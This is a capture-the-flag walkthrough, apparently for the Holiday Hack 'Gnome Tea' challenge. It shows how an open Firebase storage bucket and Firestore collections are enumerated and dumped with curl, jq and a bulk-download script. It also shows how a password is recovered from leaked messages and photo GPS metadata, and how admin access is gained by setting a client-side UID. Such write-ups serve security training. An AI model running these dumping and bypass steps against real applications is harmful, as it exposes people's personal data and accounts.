<img src="../images/GnomeTeaBanner.png"
	alt="Gnome Tea Banner"
	style="display: block; margin: 0 auto"/>
	
<img src="../images/GnomeTea.png"
	alt="Gnome Tea"
	style="display: block; margin: 0 auto"/>
	
Navigating to the Gnome Tea site, we're taken to a login page.

<img src="../images/GnomeTeaLogin.png"
	alt="Gnome Tea Login"
	style="display: block; margin: 0 auto"/>
	
We don't have credentials yet, and some cursory attempts at SQL injection seem to have no effect. But we do get some usefull information when logining in with invalid credentials:

<img src="../images/GnomeTeaLoginError.png"
	alt="Login Error"
	style="display: block; margin: 0 auto"/>

The application seems to be built on Firebase. 

There doesn't appear to be a robots.txt file. But there is a note in the source code:

<img src="../images/GnomeTeaSourceCode.png"
	alt="Source Code"
	style="display: block; margin: 0 auto"/>
	
Seems like there might be three open collections. Further, we see two .js files. /assets/index-BVLyJWJ_.js is a large file with a lot of commented out information and long lines of javascript.  I used https://beautifier.io to make it more legible.  

We find a Firebase API key and other pertinent information:

<img src="../images/GnomeTeaAPIKEY.png"
	alt="API Key"
	style="display: block; margin: 0 auto"/>

Some interesting paths:

<img src="../images/GnomeTeaPaths.png"
	alt="Paths"
	style="display: block; margin: 0 auto"/>
	
Something about secret operations:

<img src="../images/GnomeTeaSecretOperations.png"
	alt="secret_operations"
	style="display: block; margin: 0 auto"/>

and about a passhprase:

<img src="../images/GnomeTeaPassphrase.png"
	alt="Passphrase"
	style="display: block; margin: 0 auto"/>

We can get a list of objects in the stoarge bucket:

```
$ curl https://firebasestorage.googleapis.com/v0/b/holidayhack2025.firebasestorage.app/o
```

Extracting just the filenames:

```
$ curl https://firebasestorage.googleapis.com/v0/b/holidayhack2025.firebasestorage.app/o | jq '.items.[].name' | sed 's/"//g'
```

We can save the list to a file and download them all:

```
$ cat getfiles.sh              
#!/bin/bash
# script vibe coded with Claude AI 
# Check if input file is provided
if [ $# -eq 0 ]; then
    echo "Usage: $0 <input_file> [output_directory]"
    echo "Example: $0 urls.txt downloads/"
    exit 1
fi

INPUT_FILE="$1"
OUTPUT_DIR="$2"

# Check if input file exists
if [ ! -f "$INPUT_FILE" ]; then
    echo "Error: Input file '$INPUT_FILE' not found!"
    exit 1
fi

# Create output directory if it doesn't exist
mkdir -p "$OUTPUT_DIR"

# Counter for statistics
TOTAL=0
SUCCESS=0
FAILED=0

echo "Starting download from $INPUT_FILE..."
echo "Output directory: $OUTPUT_DIR"
echo "----------------------------------------"

# Read file line by line
while IFS= read -r file || [ -n "$file" ]; do
    # Skip empty lines and comments
    [[ -z "$file" || "$file" =~ ^[[:space:]]*# ]] && continue
    
    ((TOTAL++))
    
    echo "[$TOTAL] Downloading: $file"
    encodedfile="${file//\//%2F}"
    # Download with curl
    # -L: follow redirects
    # -o: save with remote filename
    # -f: fail silently on server errors
    URL="https://firebasestorage.googleapis.com/v0/b/holidayhack2025.firebasestorage.app/o/${encodedfile}?alt=media"
    echo "$URL"
    if curl -L -f -o "$OUTPUT_DIR/$(basename "$file")" "${URL}" 2>/dev/null; then
        echo "    ✓ Success"
        ((SUCCESS++))
    else
        echo "    ✗ Failed"
        ((FAILED++))
    fi
    
    echo ""
done < "$INPUT_FILE"

# Print summary
echo "----------------------------------------"
echo "Download Summary:"
echo "  Total URLs: $TOTAL"
echo "  Successful: $SUCCESS"
echo "  Failed: $FAILED"
```

They're a series of avatars and driver's licenses:

<img src="../images/GnomeTeaDriversLicense.png"
	alt="Driver's License"
	style="display: block; margin: 0 auto;
	width: 75%; height: auto"/>
	
Based on the collections and endpoints we found earlier, we can also dump a lot of information from them:

```
$ curl "https://firestore.googleapis.com/v1/projects/holidayhack2025/databases/(default)/documents/gnomes"
$ curl "https://firestore.googleapis.com/v1/projects/holidayhack2025/databases/(default)/documents/dms"
$ curl "https://firestore.googleapis.com/v1/projects/holidayhack2025/databases/(default)/documents/tea"
```

A little command line fu give sus just the content from the tea:

```
$ curl "https://firestore.googleapis.com/v1/projects/holidayhack2025/databases/(default)/documents/tea" | jq '.documents[].fields.content.stringValue'
```

We find a message about Barnaby's password

```
"😂 I heard Barnaby Briefcase is SO forgetful, he wrote his password on a sticky note and left it at the garden club! It was \"MakeRColdOutside123!\" - like, seriously Barnaby? That's your password? 🤦♂"
```

We can pull a list of emails from the gnomes database with a similar method as above: 

```
$ curl "https://firestore.googleapis.com/v1/projects/holidayhack2025/databases/(default)/documents/gnomes" | jq '.documents[].fields.email.stringValue' | sed 's/"//g'
```

Unfortunately, those arent' the right credentials.

Looking through the DMs we find an exchange between Barnaby and Glitch

<img src="../images/GnomeTeaDMPassword.png"
	alt="DM Password Hint"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
Well, we already found the drivers licenses. Per the gnomes database, Barnaby's UID is l7VS01K9GKV5ir5S8suDcwOFEpp2. We know he took the photo of his id in his hometown, so maybe there's some GPS data embedded in the image:

```
$ exiftool l7VS01K9GKV5ir5S8suDcwOFEpp2_drivers_license.jpeg | grep GPS
```

<img src="../images/GnomeTeaGPS.png"
	alt="GPS Coordinatess"
	style="display: block; margin: 0 auto"/>
	
We can convert this to decimal and look up the location on google maps:

<img src="../images/GnomeTeaGPSConverter.png"
	alt="GPS Conversion"
	style="display: block; margin: 0 auto"/>

<img src="../images/GnomeTeaGnomesville.png"
	alt="Gnomesville"
	style="display: block; margin: 0 auto"/>

We can now login with the credentials:

```
barnabybriefcase@gnomemail.dosis:gnomesville
```

Remembering our interesting endpoints form before we check the admin directory and get an access denied message.  It is nice enough, however, to tell us what we need to gain access:

<img src="../images/GnomeTeaAdminDenied.png"
	alt="Admin Denied"
	style="display: block; margin: 0 auto"/>
	
All we need to do is set the ADMIN_UID in the dev console:

<img src="../images/GnomeTeaSetUID.png"
	alt="Pwned"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

and we gain access to the passphrase

<img src="../images/GnomeTeaPwned.png"
	alt="Pwned"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
<h4 style="text-align: left;"><a href="../ACTII/GoingInReverse.md" style="text-decoration: none; color: red"</a><< Going In Reverse</h4><h4 style="text-align: right;"><a href="HackAGnome.md" style="text-decoration: none; color: green"</a>Hack-a-Gnome >></h4>